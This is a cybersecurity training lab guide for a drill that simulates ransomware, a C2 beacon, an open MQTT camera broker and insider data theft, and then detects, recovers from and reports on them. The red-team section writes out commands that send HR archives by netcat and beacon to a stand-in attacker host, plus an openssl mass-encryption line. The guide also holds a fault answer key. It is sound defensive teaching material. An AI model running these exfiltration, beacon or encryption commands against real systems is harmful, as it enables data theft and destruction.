# Lab 01-08 — Threat Simulation Drill: Ransomware, Botnet Beacon, IoT Exposure and Insider Exfiltration

| Item | Value |
|---|---|
| Lab ID | `ccst-lab-01-08-threat-simulation-drill` |
| Track / Module | Security — CCST Cybersecurity — [01 Essential Security Principles](../../README.md) |
| Level | 3 Advanced — four threats at once, detection from evidence, recovery, attacker profiling |
| Difficulty | Advanced |
| Estimated time | 240 minutes |
| Platforms | VirtualBox, Hyper-V, VMware Workstation, GNS3 |
| Requirements | Ubuntu Server 24.04 (FS1, FW1, IOT1, C2SIM), Kali or Ubuntu Desktop (ANALYST) — all free; auditd, tshark, mosquitto, netcat-openbsd from the Ubuntu archive |
| Exam mapping | CCST Cybersecurity 100-160 — 1.1, 1.2 |
| Validation status | Static review for the VM build. **Executed here:** `sim-ransomware.sh` seed/encrypt/decrypt on synthetic files and `beacon_detect.py --demo` (Python 3.13); the VM-level detections are representative |

> **Legal and ethics — read before you start.** Every "attack" in this lab is a **harmless simulation script
> written for this course**: the ransomware simulator only touches synthetic files inside a directory named
> `labshare` and refuses to run without `LAB_SIM_CONFIRM=yes`; the beacon only sends HTTP check-ins and executes
> nothing; the insider "exfiltration" moves synthetic data to a lab VM. Run the drill only on VMs you own, on a
> network with **no route to the Internet or to your home/work LAN**. Writing or running real malware, or copying
> real personal data, is illegal and unethical.

## 1. Objective

- Run four realistic but harmless threat simulations — **ransomware**, **botnet command-and-control beacon**,
  **IoT vulnerability** (anonymous cleartext MQTT) and **insider threat** (data exfiltration) — and detect each one
  from evidence (auditd, packet capture, logs).
- Restore encrypted data from an **offline backup** without using the attacker's key, and measure recovery time.
- Separate **vulnerability**, **threat**, **exploit** and **risk** for each scenario and map each event to an
  **attack vector** and a **kill-chain phase**.
- Profile the **attacker type** and **reason for the attack** from evidence, and explain what would make the
  same activity an **Advanced Persistent Threat (APT)**.
- Recommend layered (**defense-in-depth**) controls and prove two of them work by re-running the simulation.

## 2. Scenario

*Lab Example Logistics* is running its first security drill. The red-team lead (your instructor or lab partner) will
start the four simulations in an order and at times you do not know. You are the on-call analyst: you have auditd on
the file server, a capture point on the firewall and the MQTT broker logs. At the end you brief management with a
timeline, an attacker profile, the CIA impact and a prioritised list of fixes.

If you work alone, run the red-team script in section 8, task 3, in another terminal and look away from it.

## 3. Required Devices

| Device | Role | Image / packages | vCPU / RAM | Qty |
|---|---|---|---|---|
| FW1 | Router/firewall between LAN and simulated Internet, capture point | Ubuntu Server 24.04, `nftables`, `tshark` | 1 / 1 GB | 1 |
| FS1 | File server and victim host | Ubuntu Server 24.04, `auditd`, `rsync`, `netcat-openbsd`, `curl` | 1 / 2 GB | 1 |
| IOT1 | Simulated IP camera with MQTT broker | Ubuntu Server 24.04, `mosquitto`, `mosquitto-clients` | 1 / 512 MB | 1 |
| ANALYST | Analyst workstation | Kali Linux or Ubuntu Desktop, `tshark`, `mosquitto-clients`, `python3` | 2 / 4 GB | 1 |
| C2SIM | "Attacker" server on the simulated Internet | Ubuntu Server 24.04, `python3`, `netcat-openbsd` | 1 / 512 MB | 1 |
| BACKUP | Offline backup disk | Second virtual disk on FS1, attached only during backup | — | 1 |

## 4. Topology

```mermaid
flowchart LR
    subgraph LAN["LAN 10.10.10.0/24"]
      FS1["FS1 file server<br/>10.10.10.30<br/>auditd, /srv/labshare"]
      IOT1["IOT1 camera<br/>10.10.10.40<br/>MQTT 1883"]
      AN["ANALYST<br/>10.10.10.50"]
    end
    FS1 --- SW(("LAN switch"))
    IOT1 --- SW
    AN --- SW
    SW -- "eth0 10.10.10.1" --- FW1["FW1 nftables<br/>capture point"]
    FW1 -- "eth1 198.51.100.1" --- C2["C2SIM<br/>198.51.100.50<br/>HTTP 8080, nc 9001"]
```

## 5. IP Addressing Table

| Device | Interface | IPv4 | Gateway | Description |
|---|---|---|---|---|
| FW1 | eth0 | 10.10.10.1/24 | — | LAN side |
| FW1 | eth1 | 198.51.100.1/24 | — | Simulated Internet (RFC 5737) |
| FS1 | eth0 | 10.10.10.30/24 | 10.10.10.1 | Victim file server |
| IOT1 | eth0 | 10.10.10.40/24 | 10.10.10.1 | Simulated camera |
| ANALYST | eth0 | 10.10.10.50/24 | 10.10.10.1 | Analyst |
| C2SIM | eth0 | 198.51.100.50/24 | 198.51.100.1 | C2 simulator and drop server |

## 6. VLAN Table

Not applicable — one flat LAN on purpose: the flat network is one of the findings (the camera sits next to the file
server). Segmentation is built in Module 02 (Labs 02-07 and 02-08).

## 7. Configuration Files

| File | Where | Purpose |
|---|---|---|
| [scripts/sim-ransomware.sh](scripts/sim-ransomware.sh) | FS1 | `seed` synthetic files; `encrypt`/`decrypt` a `labshare` folder (safe-guarded) |
| [scripts/sim-beacon.sh](scripts/sim-beacon.sh) | FS1 | Periodic HTTP check-ins to C2SIM with optional jitter |
| [scripts/sim-insider.sh](scripts/sim-insider.sh) | FS1 (as `jdoe`) | Archive the HR folder and send it to C2SIM with netcat |
| [scripts/sim-iot-camera.sh](scripts/sim-iot-camera.sh) | IOT1 | Publishes camera telemetry to its own broker |
| [scripts/beacon_detect.py](scripts/beacon_detect.py) | ANALYST | Finds regular connection patterns in a tshark CSV |
| [configs/auditd-drill.rules](configs/auditd-drill.rules) | FS1 | File-write, HR-read and tool-execution audit rules |
| [configs/mosquitto-insecure.conf](configs/mosquitto-insecure.conf), [configs/mosquitto-hardened.conf](configs/mosquitto-hardened.conf), [configs/mosquitto-acl](configs/mosquitto-acl) | IOT1 | Before and after |
| [configs/killchain-report-template.md](configs/killchain-report-template.md) | ANALYST | Report to complete |

## 8. Implementation Steps

### Task 1 — Build and baseline (blue team)

1. Route through FW1: `sudo sysctl -w net.ipv4.ip_forward=1`; leave nftables permissive for now (the drill
   measures detection first).
2. FS1: `sudo apt install -y auditd rsync netcat-openbsd curl`; `sudo adduser --gecos "" jdoe`;
   `sudo LAB_SIM_CONFIRM=yes ./sim-ransomware.sh seed /srv/labshare`; `sudo chgrp -R jdoe /srv/labshare/hr`;
   `sudo chmod -R g+r /srv/labshare/hr`.
3. FS1: `sudo cp auditd-drill.rules /etc/audit/rules.d/60-drill.rules && sudo augenrules --load && sudo auditctl -l`.
4. **Offline backup**: attach the BACKUP disk, mount it at `/mnt/backup`,
   `sudo rsync -a --delete /srv/labshare/ /mnt/backup/labshare/`, `sudo umount /mnt/backup`, then **detach the disk
   in the hypervisor**. Record the time.
5. IOT1: install mosquitto, copy `mosquitto-insecure.conf` to `/etc/mosquitto/conf.d/lab.conf`,
   `sudo systemctl restart mosquitto`, start `./sim-iot-camera.sh &`.
6. C2SIM: `python3 -m http.server 8080 2>&1 | tee ~/c2.log` in one terminal and `nc -l 9001 > received-hr.tgz` in
   another.
7. FW1: start the capture that runs during the whole drill:
   `sudo tshark -i eth0 -w /var/tmp/drill.pcap -f "not port 22"`.

### Task 2 — Before the drill: write the risk statements

For each scenario write one line: *vulnerability* (weakness), *threat* (who/what could use it), *exploit* (how),
*risk* (likelihood × impact). Example: "Vulnerability: users can write to every finance file and the backup was
online. Threat: ransomware operator. Exploit: encryption of the share by a phished user's session. Risk: high —
finance stops for days."

### Task 3 — The drill (red team; analyst does not watch)

Run in random order with gaps of a few minutes:

```bash
# FS1 (root) - botnet beacon, 40 check-ins every 30 s +/- 5 s
./sim-beacon.sh 198.51.100.50 30 5 40 &
# ANALYST or any LAN host - IoT reconnaissance and abuse: read everything, then send a fake command
mosquitto_sub -h 10.10.10.40 -t '#' -v -C 6
mosquitto_pub -h 10.10.10.40 -t cam/lobby/cmd -m reboot
# FS1 (as jdoe) - insider exfiltration
sudo -iu jdoe bash /path/to/sim-insider.sh 198.51.100.50
# FS1 (root) - ransomware
sudo LAB_SIM_CONFIRM=yes ./sim-ransomware.sh encrypt /srv/labshare/finance
```

### Task 4 — Detect (blue team)

```bash
# FS1 - what happened to the files, who and with which program
sudo ausearch -k share_write -i --start today | grep -E "type=SYSCALL" | awk '{print $2, $3}' | head
sudo aureport -f -i --start today --summary | head
sudo ausearch -k crypto_tool -i --start today | grep -m3 "proctitle"
sudo ausearch -k hr_read -i --start today | grep -E "auid=jdoe" | head -3
sudo ausearch -k net_tool -i --start today | grep -m3 proctitle
# FW1 / ANALYST - beacon and exfiltration on the wire
tshark -r drill.pcap -Y "tcp.flags.syn==1 && tcp.flags.ack==0" -T fields -E separator=, \
  -e frame.time_epoch -e ip.src -e ip.dst -e tcp.dstport > conns.csv
python3 beacon_detect.py conns.csv
tshark -r drill.pcap -q -z conv,tcp | head -20          # the 9001 conversation: bytes LAN -> Internet
tshark -r drill.pcap -Y mqtt -T fields -e ip.src -e mqtt.topic -e mqtt.msg | head
```

### Task 5 — Respond and recover

1. Contain: on FW1 add `nft add rule inet filter forward ip daddr 198.51.100.50 drop` (create the table/chain first
   if you left FW1 without a ruleset), stop the beacon process (`pkill -f sim-beacon.sh`).
2. Recover the ransomware **without the key**: re-attach BACKUP read-only (`mount -o ro`),
   `sudo rsync -a /mnt/backup/labshare/finance/ /srv/labshare/finance/`, delete `*.locked` and the note, compare file
   counts and `sha256sum` against the pre-drill list. Record **RTO** (minutes to restore) and **RPO** (time since the
   last backup).
3. IoT: switch IOT1 to `mosquitto-hardened.conf` with the ACL, create users with `mosquitto_passwd` (it prompts), and
   prove anonymous `mosquitto_sub` is refused.
4. Insider: lock jdoe (`sudo usermod -L jdoe`), preserve `/var/log/audit/` and the pcap (copy + `sha256sum`) for HR
   and legal — evidence handling is in Module 05.

### Task 6 — Analyse and report

Complete [configs/killchain-report-template.md](configs/killchain-report-template.md): timeline in UTC, kill-chain
phase per event, attacker profile and motive, CIA impact table, the APT comparison and defense-in-depth
recommendations.

### Task 7 — Prove two controls

Re-run the beacon (blocked at FW1: no SYN-ACK in a new capture) and the IoT read (refused). Repeat the ransomware
simulation and the restore to confirm the RTO you documented.

## 9. Verification

| Check | Evidence | Proves |
|---|---|---|
| Ransomware detected | `ausearch -k share_write` shows dozens of writes/unlinks by one process in seconds | Mass-change pattern + responsible user/program |
| Beacon detected | `beacon_detect.py conns.csv` lists FS1 → 198.51.100.50:8080 as `BEACON-LIKE` | Regular C2 check-ins |
| Exfiltration detected | `ausearch -k hr_read` (auid jdoe) + `conv,tcp` shows LAN → 198.51.100.50:9001 with KB of data | Insider read + transfer |
| IoT exposure | `mosquitto_sub` from ANALYST receives camera data before hardening, `not authorised` after | Vulnerability and fix |
| Recovery | Restored file count and checksums match the pre-drill list | Backup-based recovery |
| Containment | New capture: SYNs to 198.51.100.50 without replies | Egress block works |

### Success criteria (measurable)

- [ ] All 4 simulations detected, each with at least **two** independent pieces of evidence and a UTC time.
- [ ] Ransomware restore completes from the offline backup with 20/20 finance files matching the pre-drill SHA-256
      list; RTO and RPO recorded in minutes.
- [ ] The kill-chain report places each event in a phase and names an attacker type and motive with evidence.
- [ ] After hardening: anonymous MQTT refused, beacon traffic blocked, jdoe locked — verified by re-running.
- [ ] All four faults in section 11 diagnosed.

## 10. Expected Output

Executed here on synthetic data (`beacon_detect.py --demo`, Python 3.13):

```text
source          destination      port events mean gap s    CV  verdict
10.10.10.30     198.51.100.50    8080     40       29.9  0.09  BEACON-LIKE
10.10.10.21     203.0.113.80      443     40      201.7  1.28  irregular
```

Executed here (`sim-ransomware.sh` in a scratch `labshare` directory):

```text
Seeded 30 synthetic files under .../labshare
Simulated encryption of 20 files in .../labshare/finance
HOW-TO-RESTORE-LAB.txt
invoice-1.csv.locked
invoice-10.csv.locked
```

Representative auditd output on FS1:

```text
$ sudo ausearch -k crypto_tool -i --start today | grep -m1 proctitle
type=PROCTITLE msg=audit(29/12/26 10:41:07.112:2231) : proctitle=openssl enc -aes-256-cbc -pbkdf2 -salt -pass file:/root/ransom-sim.key -in /srv/labshare/finance/invoice-1.csv -out ...
$ sudo ausearch -k hr_read -i --start today | grep -m1 SYSCALL
type=SYSCALL ... syscall=openat success=yes ... auid=jdoe uid=jdoe ... comm=tar exe=/usr/bin/tar key=hr_read
```

Representative MQTT exposure before hardening:

```text
$ mosquitto_sub -h 10.10.10.40 -t '#' -v -C 2
cam/lobby/status {"cam":"lobby","motion":1,"fw":"1.0.3"}
cam/lobby/door {"door":"main","state":"open"}
```

## 11. Troubleshooting Scenarios

| # | Fault (injected by the red team) | Symptom |
|---|---|---|
| F1 | `-e 2` appended to `/etc/audit/rules.d/99-finalize.rules` before task 1 step 3 | `augenrules --load` reports the rules are locked; `share_write` finds nothing |
| F2 | BACKUP disk left mounted read-write at `/mnt/backup/labshare` during the drill, and the simulator run on that path too | Backup copy also `.locked`; restore impossible |
| F3 | Beacon started with large jitter: `./sim-beacon.sh 198.51.100.50 30 25 40` | `beacon_detect.py` says `irregular` |
| F4 | FS1 clock in local time zone UTC+3, FW1 in UTC | Timeline shows exfiltration "before" the HR files were read |

<details><summary>Answer key</summary>

**F1 — immutable audit configuration.** `sudo auditctl -s` shows `enabled 2`; with `-e 2` the kernel refuses rule
changes until reboot. Fix: remove the finalize line, reboot, `augenrules --load`. Lesson: immutability protects
audit rules from an attacker — set it *after* your rules are final.

**F2 — online backup.** Both copies are encrypted because the backup was reachable from the compromised host. There
is no recovery without the key; in a real incident this is the moment organisations consider paying. Fix: offline
(detached), immutable or off-site copies — the 3-2-1 rule. Here, restore from the hypervisor snapshot to continue
the lab and record the lesson.

**F3 — jitter.** The coefficient of variation rises above the 0.25 threshold (≈0.5 with ±25 s on 30 s). Real
malware uses jitter to evade exactly this check. Diagnose: run with `MAX_CV` raised or look at the conversation table
— 40 small connections to one rare external host is still suspicious. Lesson: combine timing with destination
rarity, volume and user-agent (`lab-beacon/1.0`).

**F4 — time zones.** `timedatectl` on both systems shows the difference. Normalise everything to UTC before building
a timeline (`ausearch -i` prints local time; use `TZ=UTC ausearch …`). Lesson: time sync and a common time zone are
prerequisites for evidence.

</details>

## 12. Final Solution

Each threat leaves its own evidence: ransomware → bursts of `share_write` events and `openssl` executions;
botnet → regular check-ins to one external host (CV ≈ 0.1); IoT → anonymous cleartext MQTT readable and
writable by anyone on the LAN; insider → `hr_read` by jdoe followed by a large outbound transfer on TCP 9001.
Recovery used the detached backup, not the attacker's key. Fixes applied: egress filtering on FW1, MQTT
authentication + ACL + local-only cleartext listener, account lock and least privilege on HR data, offline backups.
Remaining recommendations (segmentation, EDR, DLP, MFA, awareness training) go in the report.

## 13. Lessons Learned

- A vulnerability is the open door, a threat is who might walk in, an exploit is how, risk is how likely and how bad.
- Detection needs evidence that exists *before* the incident: audit rules, captures, synchronised clocks.
- The only reliable ransomware recovery is a backup the attacker could not reach.
- Insider threats use legitimate access; only logging of *data access* (not just logins) reveals them.
- This drill took minutes; an **APT** does the same quietly over months with custom tools, persistence and a
  specific objective (espionage, sabotage) — the evidence types are the same, the patience is not.
- Cheap IoT devices often ship with open, unauthenticated services: inventory them and isolate them.

## 14. Cleanup and Reset

1. Stop simulations: `pkill -f sim-beacon.sh`, `pkill -f sim-iot-camera.sh`; stop the http.server and nc on C2SIM.
2. FS1: `sudo LAB_SIM_CONFIRM=yes ./sim-ransomware.sh decrypt /srv/labshare/finance` (if not restored),
   `sudo rm -rf /srv/labshare ~/ransom-sim.key`, `sudo rm /etc/audit/rules.d/60-drill.rules && sudo augenrules --load`,
   `sudo deluser --remove-home jdoe`.
3. IOT1: `sudo rm /etc/mosquitto/conf.d/lab.conf /etc/mosquitto/passwd /etc/mosquitto/acl && sudo systemctl restart mosquitto`.
4. FW1: `sudo nft flush ruleset`, delete `/var/tmp/drill.pcap` after you archived what you need.
5. Wipe the BACKUP virtual disk, or revert all VMs to their pre-lab snapshots.
